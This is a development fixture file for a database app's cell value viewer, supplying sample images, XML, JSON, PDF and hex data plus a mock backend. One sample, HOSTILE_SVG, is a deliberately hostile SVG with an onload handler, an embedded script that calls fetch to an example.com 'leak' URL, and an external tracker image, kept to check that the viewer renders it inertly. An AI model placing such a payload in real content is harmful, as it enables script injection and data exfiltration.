// Development only: samples for `?view=cellviewer&kind=…` (the value viewer,
// CellViewer.vue). Values come as the grid has them: binary as `0x…` hex,
// cut ones with a final `…`.
import type { CellAddress } from '../api/cells';
import type { Cell } from '../api/types';

const hex = (b: Uint8Array) => '0x' + Array.from(b, (x) => x.toString(16).toUpperCase().padStart(2, '0')).join('');
const enc = (s: string) => new TextEncoder().encode(s);

/** A PNG drawn here: a gradient, a few shapes and noise (so it weighs more than the grid's 1 KiB). */
function drawnPng(): Uint8Array {
  const c = document.createElement('canvas');
  c.width = 240;
  c.height = 160;
  const g = c.getContext('2d')!;
  const grad = g.createLinearGradient(0, 0, 240, 160);
  grad.addColorStop(0, '#3b82f6');
  grad.addColorStop(1, '#f59e0b');
  g.fillStyle = grad;
  g.fillRect(0, 0, 240, 160);
  g.fillStyle = 'rgba(255,255,255,0.85)';
  g.beginPath();
  g.arc(70, 80, 40, 0, Math.PI * 2);
  g.fill();
  g.font = 'bold 28px sans-serif';
  g.fillText('DBine', 120, 92);
  const img = g.getImageData(0, 120, 240, 40);
  let seed = 7;
  for (let i = 0; i < img.data.length; i += 4) {
    seed = (seed * 1103515245 + 12345) & 0x7fffffff;
    img.data[i + 3] = 128 + (seed % 128);
  }
  g.putImageData(img, 0, 120);
  const b64 = c.toDataURL('image/png').split(',')[1];
  return Uint8Array.from(atob(b64), (ch) => ch.charCodeAt(0));
}

/** An SVG with a script, an event handler and an external image: it must show as a picture and nothing else. */
const HOSTILE_SVG = `<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="120" viewBox="0 0 200 120" onload="alert('onload')">
  <script>alert('script'); fetch('https://example.com/leak');</script>
  <rect x="10" y="10" width="180" height="100" rx="12" fill="#10b981"/>
  <circle cx="60" cy="60" r="28" fill="#fff"/>
  <image href="https://example.com/tracker.png" x="120" y="30" width="60" height="60"/>
  <text x="100" y="112" font-size="11" fill="#fff">svg</text>
</svg>`;

const XML = '<?xml version="1.0"?><pedido id="1042" estado="enviado"><!-- de la web --><cliente><nombre>Ana Pérez</nombre><email>ana@example.com</email></cliente><items><item sku="A-1" cant="2">Taza</item><item sku="B-7" cant="1"><![CDATA[Plato <grande>]]></item></items></pedido>';

const JSON_TEXT = JSON.stringify({ cliente: { nombre: 'Ana Pérez', etiquetas: ['vip', 'web'] }, items: [{ sku: 'A-1', cant: 2, precio: 4.5 }, { sku: 'B-7', cant: 1, precio: 12 }], pagado: true, nota: null });

const PDF = enc('%PDF-1.7\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n2 0 obj << /Type /Pages /Kids [] /Count 0 >> endobj\ntrailer << /Root 1 0 R >>\n%%EOF\n');

export interface CellViewerSample {
  title: string;
  type: string;
  value: Cell;
  /** The whole value the fake `cell_value` returns (`&read=1`). */
  whole?: Cell;
}

export function cellViewerSample(kind: string): CellViewerSample {
  switch (kind) {
    case 'svg': return { title: 'logo', type: 'blob', value: hex(enc(HOSTILE_SVG)) };
    case 'xml': return { title: 'pedido', type: 'xml', value: XML };
    case 'json': return { title: 'datos', type: 'jsonb', value: JSON_TEXT };
    case 'hex': return { title: 'firma', type: 'varbinary(max)', value: hex(Uint8Array.from({ length: 5000 }, (_, i) => (i * 37 + (i >> 5)) % 256)) };
    case 'pdf': return { title: 'factura', type: 'blob', value: hex(PDF) };
    case 'cut': {
      const whole = hex(drawnPng());
      return { title: 'foto', type: 'longblob', value: whole.slice(0, 2 + 2048) + '…', whole };
    }
    default: return { title: 'foto', type: 'longblob', value: hex(drawnPng()) };
  }
}

export const sampleAddress: CellAddress = {
  connectionId: 'x',
  database: 'tienda',
  table: { kind: 'table', schema: null, name: 'productos' },
  key: [['id', 7]],
  column: 'foto',
  types: [],
};

/** A fake backend for the viewer: `cell_value` answers after a moment with
 *  `whole` (by column when it's a record), the file dialog picks a file and
 *  `read_value_file` reads it as `file`; `cancel_query` does nothing. */
export function installCellValueMock(whole: Cell | Record<string, Cell>, file: string = hex(PDF)) {
  let cb = 0;
  (window as unknown as Record<string, unknown>).__TAURI_INTERNALS__ = {
    transformCallback: () => ++cb,
    unregisterCallback: () => {},
    invoke: async (cmd: string, payload?: { args?: { column?: string } }) => {
      if (cmd === 'cell_value') {
        await new Promise((r) => setTimeout(r, 900));
        const value = whole !== null && typeof whole === 'object' ? whole[payload?.args?.column ?? ''] ?? null : whole;
        return { value, found: true, truncated: false };
      }
      if (cmd === 'plugin:dialog|open') return '/tmp/foto.png';
      if (cmd === 'read_value_file') return { value: file, size: (file.length - 2) / 2 };
      return null;
    },
  };
}

/** A grid of a table with a cut picture and a cut long text, for `?view=cellgrid`. */
export function cellGridSample() {
  const png = cellViewerSample('cut');
  const longText = 'x'.repeat(70000) + 'ñ';
  return {
    columns: [{ name: 'id', type_name: 'INT' }, { name: 'foto', type_name: 'LONGBLOB' }, { name: 'nota', type_name: 'LONGTEXT' }],
    rows: [[1, png.value, 'corta'], [2, png.value, longText.slice(0, 65536) + '…']] as Cell[][],
    whole: { foto: png.whole ?? null, nota: longText } as Record<string, Cell>,
  };
}
